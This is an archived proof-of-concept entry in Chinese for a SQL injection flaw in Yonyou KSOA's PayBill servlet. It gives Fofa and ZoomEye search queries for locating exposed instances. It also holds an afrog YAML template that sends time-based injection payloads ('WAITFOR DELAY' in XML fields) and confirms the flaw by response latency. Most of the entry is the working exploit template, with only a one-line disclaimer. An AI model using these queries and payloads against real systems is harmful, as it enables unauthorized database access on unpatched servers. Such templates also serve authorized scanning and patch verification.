---
title: 'yonyou-ksoa-paybill-sqi: 用友时空 KSOA PayBill SQL 注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友时空KSOA PayBill
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-ksoa-paybill-sqi.yaml
biupoc_url: https://poc.biu.life/ti/vZFUa6W235pEFWFiOU3u6YRUA-0kQLsYI68Hf2vo7xxtAr5WIIcf5kRXYboSezVFvp1ia9WY2sI-DIVDAgaU9SfW2YpGQRv2E-3b702fH7o-0FdMBMm4BZN8SDI
references:
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%9F%90%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%20PayBill%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4892.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3fillKP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/3316
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://www.cnblogs.com/pursue-security/p/17684767.html
- https://www.ddpoc.com/poc/DVB-2023-4909.html
---

# yonyou-ksoa-paybill-sqi: 用友时空 KSOA PayBill SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vZFUa6W235pEFWFiOU3u6YRUA-0kQLsYI68Hf2vo7xxtAr5WIIcf5kRXYboSezVFvp1ia9WY2sI-DIVDAgaU9SfW2YpGQRv2E-3b702fH7o-0FdMBMm4BZN8SDI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友时空KSOA PayBill
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="用友-时空KSOA"ZoomEye: app:"用友时空KSOA"

## PoC

```yaml
id: yonyou-ksoa-paybill-sqi

info:
  name: 用友时空 KSOA PayBill SQL 注入漏洞
  author: Observer
  severity: high
  verified: false
  description: |-
    Fofa: app="用友-时空KSOA"
    ZoomEye: app:"用友时空KSOA"
  reference:
    - https://mp.weixin.qq.com/s/F26g6YiEAB6tgKQsyAo_5w?poc_token=HKvcc2WjQN-i34WdMTGNfKvE2ncprboLkp4DGWg3
  tags: yonyou,ksoa,sqli
  created: 2023/12/06

set:
  r1: randomInt(600000, 900000)
rules:
  r0:
    request:
      method: POST
      path: /servlet/PayBill?caculate&_rnd=
      body: |
        <?xml version="1.0" encoding="UTF-8" ?><root><name>1</name><name>1</name><name>1</name><name>{{r1}}</name></root>
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1)))
    output: 
      t0: response.latency
  r1:
    request:
      method: POST
      path: /servlet/PayBill?caculate&_rnd=
      body: |
        <?xml version="1.0" encoding="UTF-8" ?><root><name>1</name><name>1'WAITFOR DELAY'0:0:5';--+</name><name>1</name><name>{{r1}}</name></root>
    expression: response.status == 200  && response.body.bcontains(bytes(string(r1))) && response.latency >= 4500
  r2:
    request:
      method: POST
      path: /servlet/PayBill?caculate&_rnd=
      body: |
        <?xml version="1.0" encoding="UTF-8" ?><root><name>1</name><name>1'WAITFOR DELAY'0:0:3';--+</name><name>1</name><name>{{r1}}</name></root>
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1))) && response.latency >= 2500
  r3:
    request:
      method: POST
      path: /servlet/PayBill?caculate&_rnd=
      body: |
        <?xml version="1.0" encoding="UTF-8" ?><root><name>1</name><name>1'WAITFOR DELAY'0:0:5';--+</name><name>1</name><name>{{randstr}}</name></root>
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1))) && response.latency >= 4500
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_yonyou-ksoa-paybill-sqi-用友时空-ksoa-paybill-sql-注入漏洞.yaml`](../../pocs/2025/2025_yonyou-ksoa-paybill-sqi-用友时空-ksoa-paybill-sql-注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-ksoa-paybill-sqi.yaml
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%9F%90%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%20PayBill%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4892.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E6%97%B6%E7%A9%BAKSOA%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3fillKP.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/3316
- https://blog.csdn.net/qq_36618918/article/details/135295845
- https://zhuanlan.zhihu.com/p/658151338
- https://www.cnblogs.com/pursue-security/p/17775843.html
- https://www.cnblogs.com/pursue-security/p/17684767.html
- https://www.ddpoc.com/poc/DVB-2023-4909.html
